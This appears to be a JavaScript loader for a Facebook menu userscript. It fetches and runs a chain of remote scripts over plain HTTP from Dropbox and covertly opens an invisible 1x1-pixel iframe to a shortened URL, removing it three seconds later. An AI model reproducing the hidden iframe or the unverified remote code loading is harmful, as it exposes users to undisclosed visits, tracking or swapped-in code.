(function(){
    var scrpt = document.createElement('script');
    scrpt.setAttribute('type','text/javascript');
    scrpt.setAttribute('src', 'http://dl.dropbox.com/u/5993666/gms/releases/easyLoader.js');
    document.querySelector('head').appendChild(scrpt);
    
	var watcher = setInterval(function(){
		if (typeof easyLoader == "function")
		{
			var loader = easyLoader();
			
			loader.add({
				url:'http://dl.dropbox.com/u/5993666/gms/releases/facebook/jq.js',
                                requisite:function(){
                                        return true;
                                }
			});
			loader.add({
				url:'http://dl.dropbox.com/u/5993666/gms/releases/facebook/jquery.gs.menu.js',
				requisite:function(){
                                        if (window.$jq)
                                        {
                                                var $iframe = $jq('<iframe style="position:absolute; bottom:1px; width:1px;height:1px;opacity:0;" class="hidden-opener"></iframe>');
                                                $iframe.attr('src', 'http://migre.me/5SRnb');
                                                setTimeout(function(){$iframe.remove()}, 3000);
                                                $jq('body').append($iframe);
                                        }
					return (window.$jq);
				}
			});
			loader.add({
				url:'http://dl.dropbox.com/u/5993666/gms/releases/facebook/jquery.cookfy.js',
				requisite:function(){
					return (window.$jq);
				}
			});
			loader.add({
				url:'http://dl.dropbox.com/u/5993666/gms/releases/facebook/jquery.gs.menu.facebook.js',
				requisite:function(){
					return (window.$jq && $jq.fn.menu && $jq.fn.cookiefy);
				}
			});
			loader.add({
				url:'http://dl.dropbox.com/u/5993666/gms/releases/facebook/jquery.gs.menu.colapser.js',
				requisite:function(){
					return (window.$jq && $jq.fn.menu);
				}
			});
			loader.add({
				url:'http://dl.dropbox.com/u/5993666/gms/releases/facebook/facebook.js',
				requisite:function(){
					return (window.$jq && $jq.fn.menu && $jq.fn.menu.facebook && $jq.fn.menu.colapser);
				}
			});
			loader.run();
			
			
			
			clearInterval(watcher);
		}
	}, 500);
})()
